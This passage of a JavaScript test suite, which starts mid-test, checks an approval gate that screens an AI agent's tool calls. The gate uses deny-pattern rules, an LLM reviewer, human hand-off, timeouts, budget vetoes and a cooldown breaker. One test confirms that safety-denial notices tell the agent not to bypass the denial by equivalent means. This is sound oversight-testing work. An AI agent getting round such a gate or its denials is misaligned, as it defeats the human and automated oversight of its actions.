  assert.equal(closed.state.settles[0].reason, 'x', '结论理由随结算保存');
  const closedDecide = closed.state.audits.find((row) => row.phase === 'decide' && row.source === 'gateway');
  assert.equal(closedDecide.reason, 'x', '审计 decide 行同步理由');

  const controller = new AbortController();
  const cancelled = makeRt(baseConfig({ fallback: 'ask', reviewer: { timeoutMs: 30000 }, human: { timeoutMs: 5000, timeoutFrom: 'request' }, ui: { humanCardDuringReview: false } }), {
    verdict: { decision: 'deny', reason: 'x', toolCalls: 0, fields: {} },
  });
  const cancelledPromise = onApprovalRequest(request(controller.signal), cancelled.next, cancelled.rt);
  for (let i = 0; i < 100 && cancelled.state.humanRegistrations.length === 0; i += 1) await delay(5);
  assert.equal(cancelled.state.humanRegistrations.length, 1, '确实交人工后才登记人工等待');
  controller.abort();
  assert.equal(await cancelledPromise, 'cancelled');
  assertSettleShape(cancelled.state.settles[0], cancelled.state, { outcome: 'cancelled', source: 'signal' });
  assert.match(cancelled.state.settles[0].subject, /npm i/, '交人工阶段结算带 subject（design §8.4）');
  assert.equal(cancelled.state.settles[0].reason, 'x', '结论理由随结算保存');
});

test('人工通道错误二分：交人工阶段普通内部异常 → rejected/error，结算 reason＝故障描述（design §12.5）', async () => {
  // 普通内部异常（登记/处理拒绝、非真实关闭）：按插件故障拒绝并保留真实原因——与真实关闭
  // （cancelled/gateway）二分；reason 是故障自身描述，交人工前的审查理由留在审查记录（§8.4）。
  const { rt, state, next } = makeRt(
    baseConfig({ fallback: 'ask', reviewer: { timeoutMs: 30000 }, human: { timeoutMs: 5000, timeoutFrom: 'handoff' }, ui: { humanCardDuringReview: false } }),
    { verdict: { decision: 'deny', reason: 'needs human', toolCalls: 0, fields: {} } },
  );
  const rawAnswer = rt.humanAnswer;
  rt.humanAnswer = (sessionId, approvalId) => {
    rawAnswer(sessionId, approvalId);
    return Promise.reject(new Error('registry boom'));
  };
  const promise = onApprovalRequest(request(), next, rt);
  for (let i = 0; i < 100 && state.humanRegistrations.length === 0; i += 1) await delay(5);
  assert.equal(state.humanRegistrations.length, 1, '确实交人工后才登记人工等待');
  assert.equal(await promise, 'rejected');
  const settle = state.settles[0];
  assertSettleShape(settle, state, { outcome: 'rejected', source: 'error' });
  assert.match(settle.reason, /人工通道内部错误.*registry boom/, '结算记录保留原始原因（design §12.5）');
  assert.match(settle.subject, /npm i/, '交人工阶段结算带 subject（design §8.4）');
  const decide = state.audits.find((row) => row.phase === 'decide' && row.source === 'error');
  assert.match(decide.reason, /人工通道内部错误.*registry boom/, '审计 decide 行同步携带真实原因');
  assert.ok(state.injections.some((text) => text.includes('registry boom')), '默认注入开关下通知携真实错误');
});

test('人工通道错误二分：审查竞速期普通内部异常 → rejected/error 并中止在飞审查、不计冷却（design §12.5/§5.3）', async () => {
  // 竞速期（审查在飞）：先按被替代标记中止在飞审查再结算——不中止会让任务体正常完结并经
  // scheduler.record 计数；被替代审查不计（§5.3），gate 侧也不补 countTimeout。
  const { rt, state, next } = makeRt(
    baseConfig({ fallback: 'ask', reviewer: { timeoutMs: 30000 }, human: { timeoutMs: 5000, timeoutFrom: 'handoff' } }),
    { reviewDelayMs: 5000 },
  );
  const rawAnswer = rt.humanAnswer;
  rt.humanAnswer = (sessionId, approvalId) => {
    rawAnswer(sessionId, approvalId);
    return Promise.reject(new Error('registry boom'));
  };
  assert.equal(await onApprovalRequest(request(), next, rt), 'rejected');
  const settle = state.settles[0];
  assertSettleShape(settle, state, { outcome: 'rejected', source: 'error' });
  assert.match(settle.reason, /人工通道内部错误.*registry boom/);
  assert.match(settle.subject, /npm i/, 'subject 可取得时必带（design §8.4）');
  assert.equal(state.reviewSignals[0].reason, REVIEW_SUPERSEDED, '在飞审查按被替代标记中止');
  assert.equal(state.countTimeouts, 0, '被替代审查不计冷却（design §5.3）');
});

test('人工通道错误二分：审查竞速期真实关闭（关闭标记）→ cancelled/gateway 回归（design §12.5）', async () => {
  const { rt, state, next } = makeRt(
    baseConfig({ fallback: 'ask', reviewer: { timeoutMs: 30000 }, human: { timeoutMs: 5000, timeoutFrom: 'handoff' } }),
    { reviewDelayMs: 5000 },
  );
  const rawAnswer = rt.humanAnswer;
  rt.humanAnswer = (sessionId, approvalId) => {
    rawAnswer(sessionId, approvalId);
    const error = new Error('human channel closed');
    error.code = HUMAN_CHANNEL_CLOSED;
    return Promise.reject(error);
  };
  assert.equal(await onApprovalRequest(request(), next, rt), 'cancelled');
  assertSettleShape(state.settles[0], state, { outcome: 'cancelled', source: 'gateway' });
  assert.equal(state.countTimeouts, 0, '关闭路径不计数');
});

test('人工通道错误二分：缺省装配（rt 无 humanClosedCode）防误判——携带 code 的错误也按普通内部异常处置（design §12.5）', async () => {
  // 防误判要点：先查标记在场再比对 code；缺省装配时不得因 undefined === undefined 把
  // 带 code 的错误误判为关闭。非对象 rejection（throw 字符串）同样归一为普通内部异常。
  const { rt, state, next } = makeRt(
    baseConfig({ fallback: 'ask', reviewer: { timeoutMs: 30000 }, human: { timeoutMs: 5000, timeoutFrom: 'handoff' }, ui: { humanCardDuringReview: false } }),
    { verdict: { decision: 'deny', reason: 'x', toolCalls: 0, fields: {} } },
  );
  delete rt.humanClosedCode;
  const rawAnswer = rt.humanAnswer;
  rt.humanAnswer = (sessionId, approvalId) => {
    rawAnswer(sessionId, approvalId);
    const error = new Error('marked');
    error.code = HUMAN_CHANNEL_CLOSED;
    return Promise.reject(error);
  };
  const marked = onApprovalRequest(request(), next, rt);
  for (let i = 0; i < 100 && state.humanRegistrations.length === 0; i += 1) await delay(5);
  assert.equal(await marked, 'rejected', '缺省装配：携带标记 code 的错误按普通内部异常拒绝');
  assertSettleShape(state.settles[0], state, { outcome: 'rejected', source: 'error' });

  const stringy = makeRt(
    baseConfig({ fallback: 'ask', reviewer: { timeoutMs: 30000 }, human: { timeoutMs: 5000, timeoutFrom: 'handoff' }, ui: { humanCardDuringReview: false } }),
    { verdict: { decision: 'deny', reason: 'x', toolCalls: 0, fields: {} } },
  );
  const rawStringy = stringy.rt.humanAnswer;
  stringy.rt.humanAnswer = (sessionId, approvalId) => {
    rawStringy(sessionId, approvalId);
    return Promise.reject('boom-string');
  };
  const stringyPromise = onApprovalRequest(request(), stringy.next, stringy.rt);
  for (let i = 0; i < 100 && stringy.state.humanRegistrations.length === 0; i += 1) await delay(5);
  assert.equal(await stringyPromise, 'rejected', '非对象 rejection 归一为普通内部异常');
  assertSettleShape(stringy.state.settles[0], stringy.state, { outcome: 'rejected', source: 'error' });
  assert.match(stringy.state.settles[0].reason, /boom-string/);
});

test('人工通道错误二分：ui.inject=off 时普通内部异常不注入，审计记 inject=no（design §12.5/§4.4）', async () => {
  const { rt, state, next } = makeRt(
    baseConfig({ fallback: 'ask', reviewer: { timeoutMs: 30000 }, human: { timeoutMs: 5000, timeoutFrom: 'handoff' }, ui: { humanCardDuringReview: false, inject: 'off' } }),
    { verdict: { decision: 'deny', reason: 'x', toolCalls: 0, fields: {} } },
  );
  const rawAnswer = rt.humanAnswer;
  rt.humanAnswer = (sessionId, approvalId) => {
    rawAnswer(sessionId, approvalId);
    return Promise.reject(new Error('registry boom'));
  };
  const promise = onApprovalRequest(request(), next, rt);
  for (let i = 0; i < 100 && state.humanRegistrations.length === 0; i += 1) await delay(5);
  assert.equal(await promise, 'rejected');
  const decide = state.audits.find((row) => row.phase === 'decide' && row.source === 'error');
  assert.equal(decide.inject, 'no', '通知开关关闭时不注入');
  assert.equal(state.injections.length, 0, '无任何注入');
});

test('结算记录：计时回调抛错 → rejected/error 且 stage 标注环节（交人工阶段补 subject）', async () => {
  const { rt, state, next } = makeRt(
    baseConfig({ fallback: 'ask', reviewer: { timeoutMs: 30000 }, human: { timeoutMs: 15, timeoutFrom: 'handoff' } }),
    { timerFireThrows: true, verdict: { decision: 'deny', reason: 'x', toolCalls: 0, fields: {} } },
  );
  await onApprovalRequest(request(), next, rt);
  const settle = state.settles[0];
  assertSettleShape(settle, state, { outcome: 'rejected', source: 'error' });
  assert.equal(settle.stage, 'human', '人工计时回调抛错按 human 环节');
  assert.match(settle.reason, /计时回调抛错/);
  assert.match(settle.subject, /npm i/, '交人工阶段的抛错结算补 subject（design §8.4，reason 保持抛错描述）');
  assert.equal(settle.queueMs, undefined, '结论无排队观测时 queueMs 明确缺失');
});

test('结算记录：应答者逃逸 → rejected/error；同步筛选先于模型解析，背景字段取得到就在场', async () => {
  const { rt, state, next } = makeRt(baseConfig(), { configThrows: true });
  const outcome = await onApprovalRequest(request(), next, rt);
  assert.equal(outcome, 'rejected');
  const settle = state.settles[0];
  assertSettleShape(settle, state, { outcome: 'rejected', source: 'error' });
  // design §4.1 同步筛选前置：screen 在模型解析之前执行，configFor 抛错时筛选已完成，
  // escalation 由筛选产物带入（旧次序「screen 未执行、escalation 缺失」不再成立）。
  assert.equal(settle.escalation, 'danger-full-access', 'configFor 抛错：screen 已先执行，escalation 在场');
  assert.equal(settle.preset, undefined);
  assert.equal(settle.origin, 'main', 'origin 只看会话形态，不依赖配置');
  assert.match(settle.reason, /审查器内部错误：/);
});

// ── 同步筛选前置（design §4.1：接管范围判定先于模型解析） ──────────

test('同步筛选前置：跳过分支在模型解析之前返回——configFor 挂死也原样下传', async () => {
  const { rt, state, next } = makeRt(baseConfig(), {
    configForNever: true,
    pre: { action: 'skip', why: 'tool not covered', fields: { action: 'skip', mode: 'rules', tool: 'grep' } },
  });
  const gatePromise = onApprovalRequest(request(), next, rt);
  await tick();
  state.nextResolvers[0]('passthrough');
  assert.equal(await gatePromise, 'passthrough', 'skip 原样下传（next 结果透传）');
  assert.equal(state.nextCalls, 1, 'next() 恰一次');
  assert.equal(state.settles.length, 0, '不落结算记录');
  assert.equal(state.timers.length, 0, '不建立任何插件计时器（含装配计时器）');
  assert.equal(state.cancels.length, 0, '不建立取消监听');
  assert.equal(state.injections.length, 0, '不注入');
});

test('同步筛选前置：规则拒绝在模型解析之前结算——configFor 挂死也立即拒绝', async () => {
  const { rt, state, next } = makeRt(baseConfig(), {
    configForNever: true,
    pre: { action: 'deny', why: 'deny pattern', reason: '键 "script" 命中模式 x', fields: { action: 'deny', tool: 'pwsh', source: 'rule' } },
  });
  const outcome = await onApprovalRequest(request(), next, rt);
  assert.equal(outcome, 'rejected');
  assert.equal(state.nextCalls, 0, '不调 next()');
  const settle = state.settles[0];
  assertSettleShape(settle, state, { outcome: 'rejected', source: 'rule' });
  assert.match(settle.subject, /npm i/, '身份背景由回查结果带入');
  assert.equal(state.timers.length, 0, '拒绝分支不建立装配计时器');
  assert.equal(state.cancels.length, 0, '拒绝分支不建立取消监听');
});

test('同步筛选前置：筛选段信号已中止 → 按取消结算，不下传不拒绝（requirements §4.1）', async () => {
  const { rt, state, next } = makeRt(baseConfig());
  const controller = new AbortController();
  controller.abort();
  const outcome = await onApprovalRequest(request(controller.signal), next, rt);
  assert.equal(outcome, 'cancelled');
  assert.equal(state.nextCalls, 0, '取消优先于下传');
  assert.equal(state.timers.length, 0, '未进入竞速段：无计时器');
  assert.equal(state.cancels.length, 0, '未武装取消监听');
  assertSettleShape(state.settles[0], state, { outcome: 'cancelled', source: 'signal' });
});

// ── 筛选竞速与规则检查故障（design §3.5.1：denyPatterns 隔离扫描参与装配竞速） ──────────

test('筛选竞速：隔离扫描挂起时装配计时器到点 → 按装配超时结算并计数，迟到扫描不改判', async () => {
  const { rt, state, next } = makeRt(baseConfig({ reviewer: { timeoutMs: 80 } }), {
    prePromise: new Promise(() => {}),
  });
  const outcome = await onApprovalRequest(request(), next, rt);
  assert.equal(outcome, 'rejected');
  assert.equal(state.nextCalls, 0, '未取得筛选结论不进入审查');
  const settle = state.settles[0];
  assertSettleShape(settle, state, { outcome: 'rejected', source: 'timeout' });
  assert.equal(settle.stage, 'assembly', '合法检查超时按装配环节结算（§3.5.1 表）');
  assert.equal(state.countTimeouts, 1, '与真实超时同路计数');
  assert.ok(state.injections.length === 1, '超时通知照常发出');
  const decide = state.audits.filter((row) => row.phase === 'decide').at(-1);
  assert.equal(decide.source, 'timeout');
});

test('筛选竞速：隔离扫描挂起时请求取消 → 按取消结算，扫描迟到值不改判', async () => {
  const { rt, state, next } = makeRt(baseConfig({ reviewer: { timeoutMs: 5000 } }), {
    prePromise: new Promise(() => {}),
  });
  const controller = new AbortController();
  const gatePromise = onApprovalRequest(request(controller.signal), next, rt);
  await tick();
  controller.abort();
  assert.equal(await gatePromise, 'cancelled');
  assert.equal(state.nextCalls, 0);
  assertSettleShape(state.settles[0], state, { outcome: 'cancelled', source: 'signal' });
  assert.equal(state.countTimeouts, 0, '取消不计数');
});

test('规则检查故障（§3.5.1 表）：合法检查未取得结论 → 按检查故障拒绝，码随行，不冒称命中', async () => {
  const { rt, state, next } = makeRt(baseConfig(), {
    pre: {
      action: 'deny',
      why: 'deny pattern check failed (E_ISOLATION_TIMEOUT)',
      reason: '规则强制检查未取得结论（E_ISOLATION_TIMEOUT），按检查故障拒绝',
      fields: { action: 'deny', tool: 'pwsh', source: 'rule-error', code: 'E_ISOLATION_TIMEOUT' },
    },
  });
  const outcome = await onApprovalRequest(request(), next, rt);
  assert.equal(outcome, 'rejected');
  assert.equal(state.nextCalls, 0, '不调 next()、不消耗 LLM');
  const settle = state.settles[0];
  assertSettleShape(settle, state, { outcome: 'rejected', source: 'rule' });
  assert.match(settle.reason, /E_ISOLATION_TIMEOUT/, '结算 reason 携带稳定错误码');
  const screen = state.audits.find((row) => row.phase === 'screen' && row.decision === 'rejected');
  assert.equal(screen.code, 'E_ISOLATION_TIMEOUT', '审计行携带稳定错误码');
  assert.equal(state.countTimeouts, 0, '检查故障走拒绝语义，不按超时计数');
});

test('规则检查故障×审批耗尽（§3.5.1 表）：期限已到 → 按装配超时同路结算', async () => {
  const { rt, state, next } = makeRt(baseConfig({ reviewer: { timeoutMs: 50 } }), {
    locateDelayMs: 80,
    pre: {
      action: 'deny',
      why: 'deny pattern check failed (E_ISOLATION_QUEUE_FULL)',
      reason: '规则强制检查未取得结论（E_ISOLATION_QUEUE_FULL），按检查故障拒绝',
      fields: { action: 'deny', tool: 'pwsh', source: 'rule-error', code: 'E_ISOLATION_QUEUE_FULL' },
    },
  });
  const outcome = await onApprovalRequest(request(), next, rt);
  assert.equal(outcome, 'rejected');
  const settle = state.settles[0];
  assertSettleShape(settle, state, { outcome: 'rejected', source: 'timeout' });
  assert.equal(settle.stage, 'assembly', '审批期限到点优先按装配超时结算');
  assert.equal(state.countTimeouts, 1);
});

test('规则检查故障通知走通道故障模板（§4.4 故障不得伪装危险判定）：非危险口径、可重试、无禁止绕过末句', async () => {
  const { rt, state, next } = makeRt(baseConfig(), {
    pre: {
      action: 'deny',
      why: 'deny pattern check failed (E_ISOLATION_CAPACITY)',
      reason: '规则强制检查未取得结论（E_ISOLATION_CAPACITY），按检查故障拒绝',
      fields: { action: 'deny', tool: 'pwsh', source: 'rule-error', code: 'E_ISOLATION_CAPACITY' },
    },
  });
  const outcome = await onApprovalRequest(request(), next, rt);
  assert.equal(outcome, 'rejected');
  const injected = state.injections[0];
  assert.match(injected, /通道故障/u, '检查故障按通道故障口径通知');
  assert.match(injected, /E_ISOLATION_CAPACITY/u, '稳定错误码随通知在场');
  assert.match(injected, /重试会重新发起一次自动审查/u);
  assert.doesNotMatch(injected, /不要用等价手段绕过该拒绝/u, '安全拒绝的禁止绕过末句不用于故障（§4.4）');
  assert.doesNotMatch(injected, /风险：/u, '检查故障无风险分级语义（未经模型审查）');
  const screen = state.audits.find((row) => row.phase === 'screen' && row.decision === 'rejected');
  assert.equal(screen.code, 'E_ISOLATION_CAPACITY', '审计行携带稳定错误码');
  assert.equal(state.settles[0].source, 'rule');
});

test('筛选竞速：审批侧胜出后经透传 signal 中止扫描（§3.5.1「停止全部相关隔离作业」）', async () => {
  const { rt, state, next } = makeRt(baseConfig({ reviewer: { timeoutMs: 80 } }), {
    prePromise: new Promise(() => {}),
  });
  const outcome = await onApprovalRequest(request(), next, rt);
  assert.equal(outcome, 'rejected', '装配计时器赢走竞速，按装配超时结算');
  const opts = state.screenCalls[0]?.opts;
  assert.ok(opts?.signal instanceof AbortSignal, 'gate 经 rt.screen 第 4 参透传可选 signal');
  assert.equal(opts.signal.aborted, true, '竞速被审批侧赢走后扫描信号被中止');
});

test('装配守卫武装点不补回筛选段耗时（design §4.1 不赠送预算）：截止恒锚定请求入口＋审查时限', async () => {
  const controller = new AbortController();
  const { rt, state, next } = makeRt(baseConfig({ reviewer: { timeoutMs: 600 } }), {
    locateDelayMs: 150,
    screenBusyMs: 100,
    onReviewStart: 'never',
    reviewDelayMs: 5000,
  });
  const gatePromise = onApprovalRequest(request(controller.signal), next, rt);
  await delay(300);
  const armed = state.timers.find((entry) => entry.label === 'assembly');
  assert.ok(armed !== undefined, '装配计时器已武装');
  // 截止＝入口＋600ms（绝对时刻）。武装发生在 ≈250ms（回查 150＋同步筛选 100）：武装时限
  // 应取武装时刻剩余 ≈350；「在武装点补回筛选耗时」的形态会武装 ≈450（只扣回查段）。
  // 窗口 (250, 400) 拦两极端（含时钟抖动余量）。
  assert.ok(armed.ms > 250 && armed.ms < 400, `武装时限取武装时刻剩余（≈350），实际 ${armed.ms}`);
  controller.abort();
  assert.equal(await gatePromise, 'cancelled');
});

test('装配预算从请求进入起算（design §4.3）：同步筛选耗时计入，计时器按剩余武装', async () => {
  const controller = new AbortController();
  const { rt, state, next } = makeRt(baseConfig({ reviewer: { timeoutMs: 600 } }), {
    locateDelayMs: 150,
    onReviewStart: 'never',
    reviewDelayMs: 5000,
  });
  const gatePromise = onApprovalRequest(request(controller.signal), next, rt);
  await delay(350);
  const armed = state.timers.find((entry) => entry.label === 'assembly');
  assert.ok(armed !== undefined, '装配计时器已武装');
  // 窗 (0,600) 仅拦两极端：上界拦满额重赠（armed=600）、下界拦耗尽钳 0；对「部分漏扣筛选耗时」的中间形态不设防（与旧断言同度）。
  // 观察点 350ms 两侧名义余量分别为 200ms（武装侧，350−筛选基线 150）与 250ms（到点侧，600−350）：预算 600 与筛选基线 150 的构造下双侧 ≥300ms 无解，取近似对称值。
  assert.ok(armed.ms < 600 && armed.ms > 0, `武装时限取剩余预算（600 − 筛选 ≈150ms），实际 ${armed.ms}`);
  controller.abort();
  assert.equal(await gatePromise, 'cancelled');
});

test('装配预算从请求进入起算（design §4.3）：同步筛选耗尽预算 → 不开始尝试，按装配超时结算', async () => {
  const { rt, state, next } = makeRt(baseConfig({ reviewer: { timeoutMs: 50 } }), {
    locateDelayMs: 70,
  });
  const outcome = await onApprovalRequest(request(), next, rt);
  assert.equal(outcome, 'rejected');
  const settle = state.settles[0];
  assertSettleShape(settle, state, { outcome: 'rejected', source: 'timeout' });
  assert.equal(settle.stage, 'assembly', '环节记装配（requirements §4.4 不开始尝试）');
  assert.equal(state.nextCalls, 0, '预算耗尽不弹卡');
  assert.equal(state.countTimeouts, 1, '与真实超时同路计数');
});

test('单请求单配置快照（design §4.1）：筛选与模型解析共用同一份快照', async () => {
  const { rt, state, next } = makeRt(baseConfig());
  let snapshotReads = 0;
  const snapshot = { revision: 7, value: rt.cfg() };
  rt.settingsSnapshot = () => {
    snapshotReads += 1;
    return snapshot;
  };
  let received;
  rt.configFor = async (_req, snap) => {
    received = snap;
    return rt.cfg();
  };
  const outcome = await onApprovalRequest(request(), next, rt);
  assert.equal(outcome, 'allowed-once');
  assert.equal(snapshotReads, 1, '请求进入时恰读一次');
  assert.equal(received, snapshot, 'configFor 收到同一份快照对象（热改不分叉本请求口径）');
});

test('结算记录：onSettle 抛错不影响结算结果', async () => {
  const { rt, state, next } = makeRt(baseConfig());
  rt.onSettle = () => {
    throw new Error('settle channel exploded');
  };
  const outcome = await onApprovalRequest(request(), next, rt);
  assert.equal(outcome, 'allowed-once');
  assert.equal(state.settles.length, 0);
});

// ── design §5.3 计数口径：计时回调抛错的中止标记 ──────────────────────────
// 两种情形的计数差异全部由中止标记承载：审查环节的计时回调抛错复用超时标记
// （按超时计数）；人工时限环节与中止侧维持被替代标记（不计数）。

test('design §5.3 审查计时回调抛错：在飞审查信号按超时标记中止（与真实超时同权计数）', async () => {
  // 时距拉大（40ms 计时 vs 5000ms 审查）：慢机上竞速不会拼错时序。
  const { rt, state, next } = makeRt(baseConfig({ reviewer: { timeoutMs: 40 } }), {
    timerFireThrows: 'review',
    reviewDelayMs: 5000,
  });
  const outcome = await onApprovalRequest(request(), next, rt);
  assert.equal(outcome, 'rejected');
  const signal = state.reviewSignals[0];
  assert.equal(signal.aborted, true, '回调抛错结算后审查信号中止');
  assert.equal(
    signal.reason.message,
    REVIEW_TIMEOUT_ABORT_MESSAGE,
    '中止标记＝超时标记：reviewer 按超时计数，不按被替代跳过',
  );
});

test('§5.3 人工计时回调抛错：在飞审查信号按被替代标记中止（不计数）', async () => {
  const cfg = baseConfig({
    fallback: 'ask',
    reviewer: { timeoutMs: 30000 },
    human: { timeoutMs: 15, timeoutFrom: 'handoff' },
  });
  const { rt, state, next } = makeRt(cfg, {
    timerFireThrows: true,
    reviewDelayMs: 5000,
    verdict: { decision: 'deny', risk: 'high', authorization: 'low', reason: 'risky', toolCalls: 0, fields: { risk: 'high', auth: 'low', tools: 0, degraded: 'none' } },
  });
  const outcome = await onApprovalRequest(request(), next, rt);
  assert.equal(outcome, 'rejected');
  assert.equal(state.reviewSignals[0].reason, REVIEW_SUPERSEDED, '人工环节的回调抛错＝他路先结算（不计数）');
});

test('§5.3 中止侧回调抛错：在飞审查信号不带超时标记（不计数）', async () => {
  const { rt, state, next } = makeRt(baseConfig(), { abortFireThrows: true, reviewDelayMs: 5000 });
  const controller = new AbortController();
  const promise = onApprovalRequest(request(controller.signal), next, rt);
  await tick();
  controller.abort(new Error('user cancel'));
  assert.equal(await promise, 'cancelled');
  const signal = state.reviewSignals[0];
  assert.equal(signal.aborted, true);
  assert.notEqual(signal.reason.message, REVIEW_TIMEOUT_ABORT_MESSAGE, '中止侧回调抛错不冒用超时标记（reviewer 按被替代跳过）');
});

test('design §5.3 计数口径端到端：审查计时回调抛错与真实超时同形——两次计数后第三次被冷却拦截', async () => {  // 公共审批流水线注入不了回调抛错（design §5.3），故在 gate 层直接驱动：fake rt 的计时器注入抛错，
  // 审查侧用最小镜像把 gate 的中止标记接到**真 scheduler**（lib/scheduler.js）上——
  // 镜像的仅是 index.js rt.review 的调度包装与 reviewer 的中止分类出口，
  // 两处各有真接线测试（冷却计数真接线用例／reviewer 用例）；本用例验证的是「两种情形在计数上同权」这一判据。
  for (const [label, throwMode] of [['计时回调抛错', true], ['真实超时', false]]) {
    const scheduler = createScheduler({ breaker: { consecutiveDenials: 2, windowDenials: 99, cooldownMs: 600000 } });
    const { rt, state, next } = makeRt(baseConfig({ reviewer: { timeoutMs: 300 } }), {
      ...(throwMode ? { timerFireThrows: 'review' } : {}),
      reviewDelayMs: 700,
    });
    const baseReview = rt.review;
    rt.review = async (req, located, pre, cfg, opts) => {
      const sessionId = typeof req?.agent?.session?.id === 'string' ? req.agent.session.id : '-';
      const result = await scheduler.run({ sessionId, callId: req?.callId }, async () => {
        const value = await baseReview(req, located, pre, cfg, opts);
        const signal = opts?.signal;
        if (signal?.aborted === true) {
          // 镜像 reviewer：非超时标记的中止＝被替代（不计数），超时标记照常计数。
          const superseded = !(signal.reason instanceof Error && signal.reason.message === REVIEW_TIMEOUT_ABORT_MESSAGE);
          const classified = { decision: 'error', reason: 'aborted', toolCalls: 0, ...(superseded ? { superseded: true } : {}) };
          if (classified.superseded !== true) scheduler.record(classified.decision);
          return classified;
        }
        return value;
      });
      if (result.ok !== true) {
        const reason = `审查未执行：${result.reason}`;
        return { decision: 'error', reason, toolCalls: 0, fields: { degraded: result.reason, reason }, stage: 'queue' };
      }
      return result.value;
    };
    // 前两次到达：各自完整结算（第 2 次的审查排队等第 1 次释放——每会话串行 1）。
    for (let index = 0; index < 2; index += 1) {
      assert.equal(await onApprovalRequest(request(), next, rt), 'rejected', `${label}：第 ${index + 1} 次到达按拒绝结算`);
    }
    for (let i = 0; i < 150 && scheduler.state().breakerOpen !== true; i += 1) await delay(20);
    assert.equal(scheduler.state().breakerOpen, true, `${label}：两次计数后冷却打开`);
    // 第三次到达：冷却拦截，审查不再发起（信号捕获数停在 2），结算点明冷却。
    assert.equal(await onApprovalRequest(request(), next, rt), 'rejected');
    assert.equal(state.reviewSignals.length, 2, `${label}：第三次审查未执行`);
    assert.match(state.settles.at(-1).reason, /breaker-open/u, `${label}：第三次结算点明冷却`);
  }
});

test('design §5.3 计数口径端到端（装配侧）：装配超时/装配计时回调抛错两次计数后，第三次被冷却拦截', async () => {
  // 装配期超时在 rt.review 之前就结算（gate 就地调 rt.countTimeout，镜像 index 接线＝scheduler.record('error')）；
  // 两次装配侧超时打开冷却后，第三次请求装配恢复正常、进入审查包装（镜像 index 的 scheduler.run 接线），
  // 由冷却拦截：LLM 不发起（在飞信号不增）、结算点明 breaker-open。
  for (const [label, mode] of [['装配真实超时', 'hang'], ['装配计时回调抛错', 'throw']]) {
    const scheduler = createScheduler({ breaker: { consecutiveDenials: 2, windowDenials: 99, cooldownMs: 600000 } });
    const { rt, state, next } = makeRt(baseConfig({ reviewer: { timeoutMs: 40 } }), {
      // 抛错模式须让装配慢于计时器：计时器到点触发回调（此时才注入抛错），装配未完成即按回调错误结算。
      ...(mode === 'throw' ? { timerFireThrows: 'assembly', configForDelayMs: 120 } : { configForNever: true }),
    });
    const cfgOf = rt.cfg;
    rt.countTimeout = () => scheduler.record('error');
    // 前两次：装配侧就地产出 rejected/timeout，各计一次。
    for (let index = 0; index < 2; index += 1) {
      assert.equal(await onApprovalRequest(request(), next, rt), 'rejected', `${label}：第 ${index + 1} 次到达按拒绝结算`);
      assert.equal(state.settles.at(-1).stage, 'assembly', `${label}：环节记装配`);
      assert.equal(state.settles.at(-1).source, 'timeout', `${label}：装配分支（含回调抛错）按装配超时结算`);
    }
    assert.equal(scheduler.state().breakerOpen, true, `${label}：两次装配超时计数后冷却打开`);
    // 第三次：装配恢复正常（覆写挂死/抛错缝），审查包装接到真调度器。
    // 预算放宽到 5000ms：前置脱敏（真实收尾界执行器）与本轮装配在预算内完成，审查竞速由
    // 冷却在 rt.review 内立即结算——不被装配竞速计时器抢先（design §4.3 装配计时器只辖
    // 装配与调度前准备段；本轮验证目标是冷却拦截而非预算耗尽）。
    const wideCfg = { ...cfgOf(), reviewer: { ...cfgOf().reviewer, timeoutMs: 5000 } };
    rt.cfg = () => wideCfg;
    rt.configFor = async () => wideCfg;
    const baseReview = rt.review;
    rt.review = async (req, located, pre, cfg, opts) => {
      const result = await scheduler.run({ sessionId: '-', callId: req?.callId }, async () => baseReview(req, located, pre, cfg, opts));
      if (result.ok !== true) {
        const reason = `审查未执行：${result.reason}`;
        return { decision: 'error', reason, toolCalls: 0, fields: { degraded: result.reason, reason }, stage: 'queue' };
      }
      return result.value;
    };
    assert.equal(await onApprovalRequest(request(), next, rt), 'rejected', `${label}：第三次按拒绝结算`);
    assert.equal(state.reviewSignals.length, 0, `${label}：第三次冷却拦截，审查未发起`);
    assert.match(state.settles.at(-1).reason, /breaker-open/u, `${label}：第三次结算点明冷却`);
  }
});

// ── 预算、时限与装配竞速（design §3.6/§4.3）——检查点4 的 gate 侧承接与装配段取消优先 ──

test('gate 预算防线：判定携带 budgetExceeded（任一项）时 allow 不兑现，降级 error 按拒绝结算（design §3.6，全预算口径）', async () => {
  const cfg = baseConfig();
  const { rt, state, next } = makeRt(cfg, {
    verdict: {
      decision: 'allow',
      authorizationBasis: { status: 'ok' },
      risk: 'low',
      authorization: 'high',
      reason: 'checked',
      toolCalls: 2,
      fields: { risk: 'low', auth: 'high', tools: 2, degraded: 'none' },
      budgetExceeded: ['modelCalls'],
    },
  });
  const outcome = await onApprovalRequest(request(), next, rt);
  assert.equal(outcome, 'rejected', '预算到界的 allow 不兑现（fail-closed）');
  const settle = state.settles[0];
  assert.equal(settle.outcome, 'rejected');
  assert.match(settle.reason, /模型结论为允许，但预算任一项实际越界，允许不兑现（越界项：modelCalls）/u, '理由点名预算项');
  const decide = state.audits.find((entry) => entry.phase === 'decide');
  assert.match(decide.degraded, /budget-exhausted:modelCalls/u, '降级标记按项进 decide 行');
  assert.equal(state.countTimeouts, 0, '预算到界不是超时，不计数');
  // 幂等清理：装配句柄收尾（finish）不因降级路径缺席。
  assert.equal(state.nextCalls, 0);
});

test('gate 预算防线全预算口径：budgetExceeded 含材质/工具类项时同样不兑现（分类豁免已移除）', async () => {
  const cfg = baseConfig();
  const { rt, state, next } = makeRt(cfg, {
    verdict: {
      decision: 'allow',
      authorizationBasis: { status: 'ok' },
      risk: 'low',
      authorization: 'high',
      reason: 'checked',
      toolCalls: 2,
      fields: { risk: 'low', auth: 'high', tools: 2, degraded: 'none' },
      budgetExceeded: ['scannedBytes', 'toolCalls'],
    },
  });
  const outcome = await onApprovalRequest(request(), next, rt);
  assert.equal(outcome, 'rejected', '材质类与工具类到界同样否决允许（requirements 3.1.5 全预算）');
  assert.match(state.settles[0].reason, /模型结论为允许，但预算任一项实际越界，允许不兑现（越界项：scannedBytes、toolCalls）/u, '越界项全部点名（、分隔）');
  const decide = state.audits.find((entry) => entry.phase === 'decide');
  assert.match(decide.degraded, /budget-exhausted:scannedBytes\+budget-exhausted:toolCalls/u, '降级标记逐项登记');
});

test('gate 预算防线理由随 language.agent 两语：en 档与审查器收敛出口同句式，不混语', async () => {
  // 同一防线两道守卫：reviewer 收敛出口与 gate 侧承接共用 agent-texts 两语字典的
  // `agent.budget.allowVeto`／`gate.budgetVeto.reason`（同句式）——en 档逐字同式（含
  // 逗号分隔），zh 档对译。硬编码单语（或漏并入字典）时任一档断言变红。
  const cfg = baseConfig({ language: { agent: 'en' } });
